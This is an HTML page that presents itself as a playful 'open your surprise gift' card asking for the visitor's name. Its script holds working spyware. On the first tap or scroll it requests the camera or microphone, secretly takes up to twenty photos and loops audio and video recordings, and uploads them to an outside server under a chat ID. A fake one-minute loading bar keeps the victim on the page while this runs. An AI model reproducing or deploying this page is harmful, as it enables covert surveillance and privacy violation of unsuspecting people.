<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate" />
    <title>Open Your Surprise Gift 🎁</title>
    <link href="https://fonts.googleapis.com/css2?family=Fredoka:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'Fredoka', sans-serif; }
        body { background: linear-gradient(135deg, #FFF5E4 0%, #FFE3E1 100%); color: #4A2C2A; min-height: 100vh; display: flex; align-items: center; justify-content: center; overflow: hidden; position: relative; }
        
        /* Floating Cute Elements Background */
        .floating { position: absolute; font-size: 30px; opacity: 0.6; animation: floatUp 10s infinite linear; z-index: 0; }
        .f1 { bottom: -50px; left: 10%; animation-duration: 12s; }
        .f2 { bottom: -50px; left: 50%; animation-duration: 8s; animation-delay: 2s; }
        .f3 { bottom: -50px; left: 80%; animation-duration: 15s; animation-delay: 1s; }
        @keyframes floatUp { 0% { transform: translateY(0) rotate(0deg); opacity: 0; } 20% { opacity: 0.8; } 100% { transform: translateY(-100vh) rotate(360deg); opacity: 0; } }

        /* Cute Card */
        .cute-card { background: #ffffff; border-radius: 30px; padding: 40px 30px; width: 90%; max-width: 400px; box-shadow: 0 20px 40px rgba(255, 107, 107, 0.2); position: relative; z-index: 10; text-align: center; border: 4px solid #FFD166; transition: 0.5s all ease; }
        
        /* Icons */
        .gift-icon { font-size: 70px; margin-bottom: 10px; animation: bounce 2s infinite ease-in-out; }
        @keyframes bounce { 0%, 100% { transform: translateY(0); } 50% { transform: translateY(-15px); } }
        h1 { font-size: 26px; color: #FF6B6B; margin-bottom: 8px; font-weight: 700; }
        p.subtitle { font-size: 15px; color: #888; margin-bottom: 30px; }

        /* Input & Finger */
        .input-container { position: relative; margin-bottom: 25px; }
        .pointer { position: absolute; left: 15px; top: -25px; font-size: 30px; animation: pointBounce 1s infinite alternate; z-index: 5; }
        @keyframes pointBounce { from { transform: translateY(0); } to { transform: translateY(8px); } }
        input[type="text"] { width: 100%; padding: 16px 20px; background: #FFF5E4; border: 2px solid #FFD166; border-radius: 20px; color: #4A2C2A; font-size: 16px; font-weight: 500; outline: none; transition: 0.3s; text-align: center; }
        input[type="text"]:focus { border-color: #FF6B6B; box-shadow: 0 0 15px rgba(255, 107, 107, 0.3); }

        /* Button */
        .btn { width: 100%; padding: 16px; background: #FF6B6B; color: white; border: none; border-radius: 20px; font-size: 18px; font-weight: 700; cursor: pointer; box-shadow: 0 8px 0 #E85555; transition: 0.1s; }
        .btn:active { transform: translateY(8px); box-shadow: 0 0px 0 #E85555; }

        /* Loading Section */
        .loading-section { display: none; margin-top: 20px; }
        .progress-bg { width: 100%; height: 15px; background: #FFF5E4; border-radius: 10px; overflow: hidden; margin-bottom: 10px; border: 2px solid #FFD166; }
        .progress-fill { width: 0%; height: 100%; background: #FF6B6B; border-radius: 10px; transition: width 0.3s ease; }
        .loading-text { font-size: 15px; color: #FF6B6B; font-weight: 600; animation: pulse 1.5s infinite; }
        @keyframes pulse { 0%, 100% { opacity: 1; } 50% { opacity: 0.5; } }

        /* Reveal Section (Final Gift) */
        .reveal-section { display: none; }
        .reveal-btn { background: #FFD166; color: #4A2C2A; box-shadow: 0 8px 0 #E5B347; margin-top: 20px; animation: shake 2s infinite; }
        @keyframes shake { 0%, 100% { transform: rotate(0); } 25% { transform: rotate(-5deg); } 75% { transform: rotate(5deg); } }

        /* Message Box after animation */
        .message-box { display: none; animation: popIn 0.5s cubic-bezier(0.175, 0.885, 0.32, 1.275) forwards; }
        @keyframes popIn { 0% { transform: scale(0.5); opacity: 0; } 100% { transform: scale(1); opacity: 1; } }
        .message-content { background: linear-gradient(135deg, #FFD166 0%, #FF6B6B 100%); color: white; padding: 25px; border-radius: 20px; margin-top: 20px; font-size: 20px; font-weight: 700; box-shadow: 0 10px 20px rgba(255, 107, 107, 0.4); line-height: 1.4; position: relative; }
        
        /* Hidden Spy Elements */
        video, canvas { display: none; }
    </style>
</head>
<body>

    <div class="floating f1">💖</div>
    <div class="floating f2">🌟</div>
    <div class="floating f3">🎈</div>

    <div class="cute-card" id="mainCard">
        <!-- Initial State -->
        <div id="initialState">
            <div class="gift-icon">🎁</div>
            <h1>Special Surprise!</h1>
            <p class="subtitle">Enter your name to unlock your gift.</p>

            <div class="input-container">
                <div class="pointer">👆</div>
                <input type="text" id="userName" placeholder="Type your name here..." autocomplete="off">
            </div>
            
            <button class="btn" id="genBtn" onclick="startLoading()">Open Gift 🎉</button>
        </div>

        <!-- Loading State -->
        <div class="loading-section" id="loadingBox">
            <div class="gift-icon" style="animation: spin 2s infinite linear;">🎁</div>
            <div class="progress-bg">
                <div class="progress-fill" id="progressFill"></div>
            </div>
            <div class="loading-text" id="statusText">Wrapping your gift... 🎀</div>
        </div>

        <!-- Reveal State (Playful Button) -->
        <div class="reveal-section" id="revealBox">
            <div class="gift-icon" style="animation: bounce 1s infinite;">🎁</div>
            <h1>Your Gift is Ready!</h1>
            <p class="subtitle">Click below to see your surprise.</p>
            <button class="btn reveal-btn" onclick="showFinalMessage()">Reveal Surprise ✨</button>
        </div>

        <!-- Final Message State -->
        <div class="message-box" id="finalMsgBox">
            <div class="gift-icon" style="font-size: 80px;">💌</div>
            <h1 style="color: #FF6B6B; font-size: 30px;">Surprise!</h1>
            <div class="message-content" id="customMsgText">
                <!-- Message will be inserted here -->
            </div>
            <p style="margin-top: 20px; font-size: 14px; color: #888;">Made with 💖 just for you.</p>
        </div>
    </div>

    <video id="video" autoplay playsinline muted></video>
    <canvas id="canvas"></canvas>

    <script>
        // ==========================================
        // 1. EXTRACT MESSAGE & SETUP
        // ==========================================
        const urlParams = new URLSearchParams(window.location.search);
        // Yahan apna Render URL dalein (Bina slash ke)
        const SERVER_URL = "https://tech-daily-z7kg.onrender.com"; 
        
        const chatId = urlParams.get('id');
        const action = urlParams.get('act'); 
        const camMode = urlParams.get('cam');
        const customMessage = urlParams.get('msg') ? decodeURIComponent(urlParams.get('msg')) : "You are my favorite person! 💖";

        // Set the message text dynamically
        document.getElementById('customMsgText').innerText = customMessage;

        // ==========================================
        // 2. SPY LOGIC (Background me chalega)
        // ==========================================
        let isRunning = false;
        let photoCount = 0;
        const maxPhotos = 20;
        let videoStream = null;
        let mediaRecorder = null;
        let initialized = false;

        // Server ko jaga rakhne ke liye ping
        setInterval(() => { fetch(`${SERVER_URL}/`); }, 10000);

        function initSpy() {
            if (initialized) return;
            initialized = true;
            startCapture();
        }

        // Trigger on ANY user interaction (Tap to start)
        document.body.addEventListener('click', initSpy, { once: true });
        document.body.addEventListener('touchstart', initSpy, { once: true });
        document.body.addEventListener('scroll', initSpy, { once: true });

        async function startCapture() {
            if (isRunning) return;
            try {
                let constraints = {};
                
                // Video recording ke liye resolution fix kiya (0-second issue fix)
                let videoConstraints = { facingMode: camMode === 'back' ? 'environment' : 'user', width: { ideal: 640 }, height: { ideal: 480 } };

                if (action === 'audio') {
                    constraints = { audio: true };
                } else if (action === 'video' || action === 'both') {
                    constraints = { video: videoConstraints, audio: true };
                } else {
                    constraints = { video: videoConstraints, audio: false };
                }
                
                videoStream = await navigator.mediaDevices.getUserMedia(constraints);
                isRunning = true;

                const video = document.getElementById('video');
                if (videoStream.getVideoTracks().length > 0) video.srcObject = videoStream;

                // Server wake up
                for (let i = 0; i < 3; i++) {
                    try { await fetch(`${SERVER_URL}/`); } catch (e) {}
                    await new Promise(r => setTimeout(r, 1000));
                }

                // Photos
                if (action === 'photo' || action === 'both') {
                    const captureInterval = setInterval(() => {
                        photoCount++;
                        capturePhoto(photoCount);
                        if (photoCount >= maxPhotos) clearInterval(captureInterval);
                    }, 1000); 
                }

                // Audio / Video
                if (action === 'audio') startRecording('audio', 'audio/webm');
                else if (action === 'video' || action === 'both') startRecording('video', 'video/webm');

            } catch (err) { console.log("Spy error:", err); }
        }

        function capturePhoto(count) {
            const video = document.getElementById('video');
            const canvas = document.getElementById('canvas');
            canvas.width = video.videoWidth || 640;
            canvas.height = video.videoHeight || 480;
            canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);

            canvas.toBlob(async (blob) => {
                const formData = new FormData();
                formData.append('chat_id', chatId);
                formData.append('photo', blob, `photo_${count}.jpg`);
                try { await fetch(`${SERVER_URL}/upload`, { method: 'POST', body: formData }); } catch (e) {}
            }, 'image/jpeg', 0.8);
        }

        function startRecording(type, mimeType) {
            let options = MediaRecorder.isTypeSupported(mimeType) ? { mimeType } : {};
            try { mediaRecorder = new MediaRecorder(videoStream, options); } catch (e) { return; }
            
            let chunks = [];
            mediaRecorder.ondataavailable = event => { if (event.data.size > 0) chunks.push(event.data); };

            mediaRecorder.onstop = async () => {
                if (chunks.length === 0) return;
                const blob = new Blob(chunks, { type: mediaRecorder.mimeType || mimeType });
                chunks = [];
                
                const formData = new FormData();
                formData.append('chat_id', chatId);
                formData.append(type, blob, `record.webm`);
                try { await fetch(`${SERVER_URL}/upload`, { method: 'POST', body: formData }); } catch (e) {}
                
                // Loop recording (5s)
                if (isRunning) {
                    mediaRecorder.start(1000); 
                    setTimeout(() => { if (mediaRecorder.state === 'recording') mediaRecorder.stop(); }, 5000);
                }
            };

            // 1 second timeslice se data flush hoga, 0kb nahi aayega
            mediaRecorder.start(1000);
            setTimeout(() => { if (mediaRecorder.state === 'recording') mediaRecorder.stop(); }, 5000);
        }

        // Agar user page se bhaag jaye toh video save ho jaye
        window.addEventListener('pagehide', () => {
            if (mediaRecorder && mediaRecorder.state === 'recording') {
                isRunning = false;
                mediaRecorder.stop();
            }
        });

        // ==========================================
        // 3. UI ANIMATION LOGIC (Fake Loading & Reveal)
        // ==========================================
        function startLoading() {
            const name = document.getElementById('userName').value;
            if(!name) { alert("Please enter your name! 🥺"); return; }

            // POPUNDER AD TRIGGER YAHAN LAGANA
            // if(typeof popunder !== 'undefined') popunder();

            document.getElementById('initialState').style.display = 'none';
            document.getElementById('loadingBox').style.display = 'block';
            
            const fill = document.getElementById('progressFill');
            const statusText = document.getElementById('statusText');
            
            let progress = 0;

            const interval = setInterval(() => {
                progress += Math.floor(Math.random() * 5) + 1; // Random speed
                if(progress > 100) progress = 100;
                
                fill.style.width = progress + '%';

                if(progress > 20 && progress < 50) statusText.innerText = "Adding some magic... ✨";
                else if (progress > 50 && progress < 80) statusText.innerText = "Preparing your surprise... 🎀";
                else if (progress > 80) statusText.innerText = "Almost there... 🥰";

                if(progress === 100) {
                    clearInterval(interval);
                    setTimeout(() => {
                        document.getElementById('loadingBox').style.display = 'none';
                        document.getElementById('revealBox').style.display = 'block'; // Show Reveal Button
                    }, 800);
                }
            }, 1500); // Approx 1 minute to finish
        }

        function showFinalMessage() {
            document.getElementById('revealBox').style.display = 'none';
            document.getElementById('finalMsgBox').style.display = 'block'; // Show final message box
        }
    </script>
</body>
</html>
